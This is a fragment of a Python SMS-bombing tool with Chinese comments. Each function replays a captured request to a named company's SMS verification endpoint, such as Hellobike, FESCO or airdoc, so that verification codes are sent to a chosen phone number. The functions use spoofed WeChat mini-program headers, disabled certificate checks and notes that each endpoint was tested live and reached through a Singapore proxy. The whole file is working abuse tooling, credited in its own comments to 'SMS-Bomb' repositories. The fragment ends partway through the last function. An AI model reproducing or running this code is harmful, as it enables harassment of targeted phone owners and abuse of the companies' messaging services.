    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/plain, */*',
    })
    url = 'https://apis.niuxuezhang.cn/v1/sms-code'

    if dry_run:
        try:
            r = sess.get('https://apis.niuxuezhang.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Niuxuezhang dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Niuxuezhang dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'phone': phone}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Niuxuezhang失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Niuxuezhang{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('status')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Niuxuezhang：发送失败 {j.get("msg") or j.get("status")}')
    return None


def igetcool(tab, browser, phone, dry_run=True):
    """igetcool（igetcool-gateway.igetcool.com）语音验证码接口（2026-12-25 实测）

    来自 GitHub `ceamcel/vibeBoom` 的 `main/smsBoomAndPhoneBoom.py`（138 域名 GET 列表），
    纯 HTTP GET、无图形码：

      GET https://igetcool-gateway.igetcool.com/app-api-user-server/white/sms/voice.json
          ?phone=<手机号>&smstype=1
      → {"code":10000,"msg":"发送成功","friendlyMsg":"发送成功",…}      成功
      → 非法号 12345: {"code":400037,"msg":"手机号长度必须11位"}        双测通过
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Accept': 'application/json, text/plain, */*',
    })
    url = 'https://igetcool-gateway.igetcool.com/app-api-user-server/white/sms/voice.json'

    if dry_run:
        try:
            r = sess.get('https://igetcool-gateway.igetcool.com/', timeout=(8, 20), verify=False)
            logger.info(f'Igetcool dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Igetcool dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'phone': phone, 'smstype': '1'}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Igetcool失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Igetcool{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '10000':
        return text
    if isinstance(j, dict):
        logger.info(f'Igetcool：发送失败 {j.get("msg") or j.get("code")}')
    return None


def airdoc(tab, browser, phone, dry_run=True):
    """airdoc 名医在线（mpc-user.airdoc.com）短信接口（2026-12-25 实测）

    来自 GitHub `12346free/SMS-Bomb` 的 `秋刀月电话轰炸.py`（135 域名请求函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://mpc-user.airdoc.com/api/user/verify
      json {"phone": "<手机号>"}
      → {"status":"success","msg":"发送成功","data":0,"err_code":""}        成功
      → 非法号 12345: {"error_code":100303,"message":"手机号码不符合规范"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) '
                       'AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 '
                       'MicroMessenger/8.0.46(0x18002e16) NetType/WIFI Language/zh_CN'),
        'content-type': 'application/json',
    })
    url = 'https://mpc-user.airdoc.com/api/user/verify'

    if dry_run:
        try:
            r = sess.get('https://mpc-user.airdoc.com/', timeout=(8, 20), verify=False)
            logger.info(f'Airdoc dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Airdoc dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'phone': phone}, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Airdoc失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Airdoc{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and (str(j.get('error_code')) == '0' or j.get('status') == 'success'):
        return text
    if isinstance(j, dict):
        logger.info(f'Airdoc：发送失败 {j.get("message") or j.get("msg") or j.get("error_code")}')
    return None


def miaozo(tab, browser, phone, dry_run=True):
    """miaozo（api.miaozo.com）登录短信接口（2026-12-25 实测）

    来自 GitHub `12346free/SMS-Bomb` 的 `秋刀月电话轰炸.py`（135 域名请求函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://api.miaozo.com/app/sms/v2/login
      json {"cellphone": "<手机号>", "client": {"timestamp": …, "identity": …, "sign": …}}
      → {"a":0,"m":"验证码已发送","success":true,"e":"0","d":{…}}   成功
      → 非法号 12345: {"success":false,"code":"SMS_ILLEGAL_CELLHONE","message":"无效手机号"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import json

    import requests

    headers = {
        'Host': 'api.miaozo.com',
        'Connection': 'keep-alive',
        'ApplicationVersion': '6.4.4',
        'PhoneModel': 'iPhone 11<iPhone12,1>,iOS 14.7',
        'content-type': 'application/json',
        'WechatVersion': '8.0.48,3.3.5',
        'ApplicationSource': 'miniPrograme',
        'Accept-Encoding': 'gzip,compress,br,deflate',
        'User-Agent': ('Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) '
                       'AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 '
                       'MicroMessenger/8.0.48(0x18003030) NetType/WIFI Language/zh_CN'),
        'Referer': 'https://servicewechat.com/wx983bc7fc0880eb68/278/page-frame.html',
    }
    url = 'https://api.miaozo.com/app/sms/v2/login'
    body = json.dumps({
        'cellphone': phone,
        'client': {
            'timestamp': 1718183588,
            'identity': 'ec66fd8d-105d-4dab-936d-eee301ce25ad',
            'sign': '5025d5b62cc7857f3ee6b66d679f405c',
        },
    })

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.miaozo.com/', timeout=(8, 20), verify=False)
            logger.info(f'Miaozo dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Miaozo dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data=body, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Miaozo失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Miaozo{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('success') is True:
        return text
    if isinstance(j, dict):
        logger.info(f'Miaozo：发送失败 {j.get("message") or j.get("code")}')
    return None


def uqbike(tab, browser, phone, dry_run=True):
    """优趣骑行（client3.uqbike.cn）短信接口（2026-12-25 实测）

    来自 GitHub `12346free/SMS-Bomb` 的 `秋刀月电话轰炸.py`（135 域名请求函数）
    fake requests 捕获重放，纯 HTTP GET、无图形码：

      GET https://client3.uqbike.cn/sms/sendAuthCode.do?accountId=10964&phone=<手机号>
      → {"code":0,"msg":"操作成功","data":"发送短信成功"}          成功
      → 非法号 12345: {"code":"-20007","msg":"手机号码格式错误"}   双测通过

    海外可达：新加坡代理 GET 200。
    """
    import requests

    headers = {
        'Host': 'client3.uqbike.cn',
        'Connection': 'keep-alive',
        'U-App-VERSION': '3.8.1',
        'T-Mp-En-Version': 'release',
        'content-type': 'application/json',
        'userId': '-1',
        'T-App-Version': '3.8.1',
        'orderSource': '3',
        'Accept-Encoding': 'gzip,compress,br,deflate',
        'User-Agent': ('Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) '
                       'AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 '
                       'MicroMessenger/8.0.48(0x18003030) NetType/WIFI Language/zh_CN'),
        'Referer': 'https://servicewechat.com/wxaa0728b53355068c/10/page-frame.html',
    }
    url = 'https://client3.uqbike.cn/sms/sendAuthCode.do'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://client3.uqbike.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Uqbike dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Uqbike dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'accountId': '10964', 'phone': phone},
                     headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Uqbike失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Uqbike{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and (str(j.get('code')) == '0' or str(j.get('ret')) == '1'):
        return text
    if isinstance(j, dict):
        logger.info(f'Uqbike：发送失败 {j.get("msg") or j.get("code") or j.get("ret")}')
    return None


def fesco(tab, browser, phone, dry_run=True):
    """FESCO（zxh.fesco.com.cn）短信接口（2026-12-25 实测）

    来自 GitHub `12346free/SMS-Bomb` 的 `秋刀月电话轰炸.py`（135 域名请求函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://zxh.fesco.com.cn/api/user/GetVerFicationCode
      json {"sPhone": "<手机号>"}   + token: ""
      → {"error_code":0,"message":"发送成功^^","data":[]}       成功
      → 非法号 12345: {"code":500,"msg":"…参数名: source"}      双测通过

    海外可达：新加坡代理 POST 200。
    """
    import json

    import requests

    headers = {
        'Connection': 'keep-alive',
        'token': '',
        'content-type': 'application/json',
        'Accept-Encoding': 'gzip,compress,br,deflate',
        'User-Agent': ('Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) '
                       'AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 '
                       'MicroMessenger/8.0.46(0x18002e16) NetType/WIFI Language/zh_CN'),
        'Referer': 'https://servicewechat.com/wx61be4d55a292f888/34/page-frame.html',
    }
    url = 'https://zxh.fesco.com.cn/api/user/GetVerFicationCode'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://zxh.fesco.com.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Fesco dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Fesco dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data=json.dumps({'sPhone': phone}), headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Fesco失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Fesco{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('error_code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Fesco：发送失败 {j.get("message") or j.get("msg") or j.get("code")}')
    return None


def m120(tab, browser, phone, dry_run=True):
    """120健康（m.120.net）短信接口（2026-12-25 实测）

    来自 GitHub `12346free/SMS-Bomb` 的 `秋刀月电话轰炸.py`（135 域名请求函数）
    fake requests 捕获重放，纯 HTTP POST form、无图形码：

      POST https://m.120.net/free/new_send
      form {"account": "<手机号>", "type": "fast"}
      → {"status":"success","msg":"发送成功","data":0,"err_code":""}          成功
      → 非法号 12345: {"status":"fail","msg":"手机号或邮箱格式错误",…}        双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'm.120.net',
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'X-Requested-With': 'XMLHttpRequest',
        'Accept-Language': 'zh-cn',
        'Accept-Encoding': 'gzip, deflate, br',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': 'https://m.120.net',
        'User-Agent': ('Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) '
                       'AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 '
                       'MicroMessenger/8.0.46(0x18002e16) NetType/WIFI Language/zh_CN'),
        'Connection': 'keep-alive',
        'Referer': 'https://m.120.net/free',
    }
    url = 'https://m.120.net/free/new_send'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://m.120.net/', timeout=(8, 20), verify=False)
            logger.info(f'M120 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'M120 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'account': phone, 'type': 'fast'}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'M120失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----M120{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('status') == 'success':
        return text
    if isinstance(j, dict):
        logger.info(f'M120：发送失败 {j.get("msg") or j.get("status")}')
    return None


def top8341(tab, browser, phone, dry_run=True):
    """8341.top（www.8341.top）短信接口（2026-12-25 实测）

    来自 GitHub `12346free/SMS-Bomb` 的 `秋刀月电话轰炸.py`（135 域名请求函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://www.8341.top/sys/tabUser/sms
      json {"phone": "<手机号>"}
      → {"code":0,"msg":"操作成功","data":"发送短信成功"}      成功
      → 非法号 12345: {"code":500002,"msg":"手机号码长度不对！"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import json

    import requests

    headers = {
        'content-type': 'application/json',
        'Accept-Encoding': 'gzip,compress,br,deflate',
        'User-Agent': ('Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) '
                       'AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 '
                       'MicroMessenger/8.0.48(0x18003030) NetType/WIFI Language/zh_CN'),
        'Referer': 'https://servicewechat.com/wx0e75b2cce830f980/37/page-frame.html',
    }
    url = 'https://www.8341.top/sys/tabUser/sms'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.8341.top/', timeout=(8, 20), verify=False)
            logger.info(f'Top8341 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Top8341 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data=json.dumps({'phone': phone}), headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Top8341失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Top8341{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Top8341：发送失败 {j.get("msg") or j.get("code")}')
    return None


def zaiguahao(tab, browser, phone, dry_run=True):
    """在挂号（168api-tyxcx.zaiguahao.com）短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py`（62 个 send_*/短信N 函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://168api-tyxcx.zaiguahao.com/api/common/smsSend
      json {"applets_id": 1352, "phone": "<手机号>"}
      → {"code":200,"msg":"发送成功","data":[],"url":"","wait":3}     成功
      → 非法号 12345: {"code":403,"msg":"手机号格式不正确"}           双测通过

    海外可达：新加坡代理 POST 200。
    """
    import json

    import requests

    headers = {
        'Host': '168api-tyxcx.zaiguahao.com',
        'Connection': 'keep-alive',
        'charset': 'utf-8',
        'openid': 'oV6zA6w65irzV1-yy9fI-q2XoQfs',
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; V2403A Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/134.0.6998.136 '
                       'Mobile Safari/537.36 XWEB/1340157 MMWEBSDK/20240404 MMWEBID/9375 '
                       'MicroMessenger/Lite Luggage/4.2.3 QQ/9.2.10.29070 NetType/WIFI '
                       'Language/zh_CN ABI/arm64 MiniProgramEnv/android'),
        'content-type': 'application/json',
        'Accept-Encoding': 'gzip,compress,br,deflate',
        'token': '',
        'Referer': 'https://servicewechat.com/wxf254782886c95eb0/6/page-frame.html',
    }
    url = 'https://168api-tyxcx.zaiguahao.com/api/common/smsSend'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://168api-tyxcx.zaiguahao.com/', timeout=(8, 20), verify=False)
            logger.info(f'Zaiguahao dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Zaiguahao dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data=json.dumps({'applets_id': 1352, 'phone': phone}),
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Zaiguahao失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Zaiguahao{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Zaiguahao：发送失败 {j.get("msg") or j.get("code")}')
    return None


def lvcchong(tab, browser, phone, dry_run=True):
    """绿橙（appapi.lvcchong.com）注册短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py`（62 个 send_*/短信N 函数）
    fake requests 捕获重放，纯 HTTP POST form、无图形码：

      POST https://appapi.lvcchong.com/sendRegisterSms?channelMessage=LVCC-WP-PH_3.0.0_Tencent-G9
      form {"mobile": "<手机号>", "ownerId": "484"}
      → {"code":200,"data":1,"success":true}                        成功
      → 非法号 12345: {"code":-1,"success":false,"message":"请输入正确的手机号！"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'appapi.lvcchong.com',
        'Connection': 'keep-alive',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781'
                       '(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF '
                       'WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf254100e) XWEB/16283'),
        'xweb_xhr': '1',
        'Content-Type': 'application/x-www-form-urlencoded',
        'token': '',
        'Accept': '*/*',
        'Sec-Fetch-Site': 'cross-site',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Dest': 'empty',
        'Referer': 'https://servicewechat.com/wx69c84cc2efc92c40/3/page-frame.html',
        'Accept-Language': 'zh-CN,zh;q=0.9',
    }
    url = 'https://appapi.lvcchong.com/sendRegisterSms'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://appapi.lvcchong.com/', timeout=(8, 20), verify=False)
            logger.info(f'Lvcchong dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Lvcchong dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, params={'channelMessage': 'LVCC-WP-PH_3.0.0_Tencent-G9'},
                      data={'mobile': phone, 'ownerId': '484'}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Lvcchong失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Lvcchong{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('success') is True:
        return text
    if isinstance(j, dict):
        logger.info(f'Lvcchong：发送失败 {j.get("message") or j.get("code")}')
    return None


def hellobike(tab, browser, phone, dry_run=True):
    """哈啰（api.hellobike.com）短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py`（62 个 send_*/短信N 函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://api.hellobike.com/api?user.account.sendCodeV2
      json {"action":"user.account.sendCodeV2","systemCode":"C8","env":"pro","mobile":"<手机号>"}
      → {"code":0,"data":{"ok":true}}                               成功
      → 非法号 12345: {"code":118,"msg":"手机号格式与所选地区不匹配…"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'api.hellobike.com',
        'Connection': 'keep-alive',
        'charset': 'utf-8',
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; V2403A Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/134.0.6998.136 '
                       'Mobile Safari/537.36 XWEB/1340125 MMWEBSDK/20240404 MMWEBID/9375 '
                       'MicroMessenger/Lite Luggage/4.2.3 QQ/9.2.10.29070 NetType/WIFI '
                       'Language/zh_CN ABI/arm64 MiniProgramEnv/android'),
        'content-type': 'application/json',
        'Accept-Encoding': 'gzip,compress,br,deflate',
        'Referer': 'https://servicewechat.com/wx5b8f2b678eb20a9b/120/page-frame.html',
    }
    url = 'https://api.hellobike.com/api?user.account.sendCodeV2'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.hellobike.com/', timeout=(8, 20), verify=False)
            logger.info(f'Hellobike dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Hellobike dry-run 异常 {type(e).__name__}')
        return None

    data = {'action': 'user.account.sendCodeV2', 'systemCode': 'C8', 'env': 'pro',
            'mobile': phone}
    try:
        r = sess.post(url, json=data, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Hellobike失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Hellobike{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Hellobike：发送失败 {j.get("msg") or j.get("code")}')
    return None


def jswxjy(tab, browser, phone, dry_run=True):
    """江苏微信教育（w.jswxjy.top）短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py`（62 个 send_*/短信N 函数）
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://w.jswxjy.top/prod-api/api/stu/user/getVerificationCode
      json {"type": "1", "phone": "<手机号>"}
      → {"code":200,"msg":"操作成功",…,"success":true}      成功
      → 非法号 12345: {"msg":"数据不合法：手机号","code":500}   双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'w.jswxjy.top',
        'Connection': 'keep-alive',
        'charset': 'utf-8',
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; V2403A Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/134.0.6998.136 '
                       'Mobile Safari/537.36 XWEB/1340125 MMWEBSDK/20240404 MMWEBID/9375 '
                       'MicroMessenger/Lite Luggage/4.2.3 QQ/9.2.10.29070 NetType/WIFI '
                       'Language/zh_CN ABI/arm64 MiniProgramEnv/android'),
        'content-type': 'application/json',
        'Referer': 'https://servicewechat.com/wx6073650033a275e2/20/page-frame.html',
    }
    url = 'https://w.jswxjy.top/prod-api/api/stu/user/getVerificationCode'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://w.jswxjy.top/', timeout=(8, 20), verify=False)
            logger.info(f'Jswxjy dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Jswxjy dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'type': '1', 'phone': phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Jswxjy失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Jswxjy{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Jswxjy：发送失败 {j.get("msg") or j.get("code")}')
    return None


def ddzuwu(tab, browser, phone, dry_run=True):
    """点点租/嘟嘟屋（api-smart.ddzuwu.com）登录短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py` send_ddzuwu_sms，
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://api-smart.ddzuwu.com/api/users/login/send-sms
      json {"phone": "<手机号>"}
      → {"status":"success","code":200,"message":"短信发送成功",…}     成功
      → 非法号 12345: {"status":"error","code":422,"message":"手机号码格式不正确"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'api-smart.ddzuwu.com',
        'Connection': 'keep-alive',
        'authorization': 'Bearer',
        'charset': 'utf-8',
        'os': '2',
        'x-requested-with': 'XMLHttpRequest',
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; V2403A Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/134.0.6998.136 '
                       'Mobile Safari/537.36 XWEB/1340125 MMWEBSDK/20240404 MMWEBID/9375 '
                       'MicroMessenger/Lite Luggage/4.2.3 QQ/9.2.10.29070 NetType/WIFI '
                       'Language/zh_CN ABI/arm64 MiniProgramEnv/android'),
        'content-type': 'application/json',
        'version': '0.2.14',
        'platform': '4',
        'accept': 'application/json, text/plain, */*',
        'Referer': 'https://servicewechat.com/wx1ddfd14e6640833a/51/page-frame.html',
    }
    url = 'https://api-smart.ddzuwu.com/api/users/login/send-sms'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api-smart.ddzuwu.com/', timeout=(8, 20), verify=False)
            logger.info(f'Ddzuwu dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Ddzuwu dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'phone': phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Ddzuwu失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Ddzuwu{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Ddzuwu：发送失败 {j.get("message") or j.get("msg") or j.get("code")}')
    return None


def fanzhi(tab, browser, phone, dry_run=True):
    """梵智（api.fanzhi.cn）登录短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py` send_request12，
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://api.fanzhi.cn/common/security/message/send
      json {"type":"sms","val":"86+<手机号>","from":"c-login","validate":{"captcha":"dolore"}}
      → {"code":10000,"message":"success","data":{"messageId":…}}      成功
      → 非法号 12345: {"code":10001,"message":"手机号格式错误"}        双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'api.fanzhi.cn',
        'gw-session-id': 'ne7ws46a',
        'gw-request-scene-type': 'wxapp',
        'gw-request-organize-id': '32545',
        'gw-request-mini-app-id': 'wx5b5871639c529aeb',
        'gw-request-shop-id': '653621',
        'content-type': 'application/json;charset=utf-8',
    }
    url = 'https://api.fanzhi.cn/common/security/message/send'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.fanzhi.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Fanzhi dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Fanzhi dry-run 异常 {type(e).__name__}')
        return None

    data = {'type': 'sms', 'val': '86+' + phone, 'from': 'c-login',
            'validate': {'captcha': 'dolore'}}
    try:
        r = sess.post(url, json=data, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Fanzhi失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Fanzhi{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '10000':
        return text
    if isinstance(j, dict):
        logger.info(f'Fanzhi：发送失败 {j.get("message") or j.get("code")}')
    return None


def chetuoche(tab, browser, phone, dry_run=True):
    """车拖车（api.chetuoche.net）短信接口（2026-12-25 实测）

    来自 GitHub `MallocPointer/SMSBoom-Terminal` 的 `SMSBoom.py` send_request19，
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://api.chetuoche.net/api/user/sendYzmV2
      json {"user_type":"customer","phone":"<手机号>","purpose":"2","smsType":"1"}
      → {"status":"0","msg":"成功","data":null}                    成功
      → 非法号 12345: {"status":"1","msg":"手机号格式不正确"}      双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    url = 'https://api.chetuoche.net/api/user/sendYzmV2'

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'Content-Type': 'application/json',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
    })

    if dry_run:
        try:
            r = sess.get('https://api.chetuoche.net/', timeout=(8, 20), verify=False)
            logger.info(f'Chetuoche dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Chetuoche dry-run 异常 {type(e).__name__}')
        return None

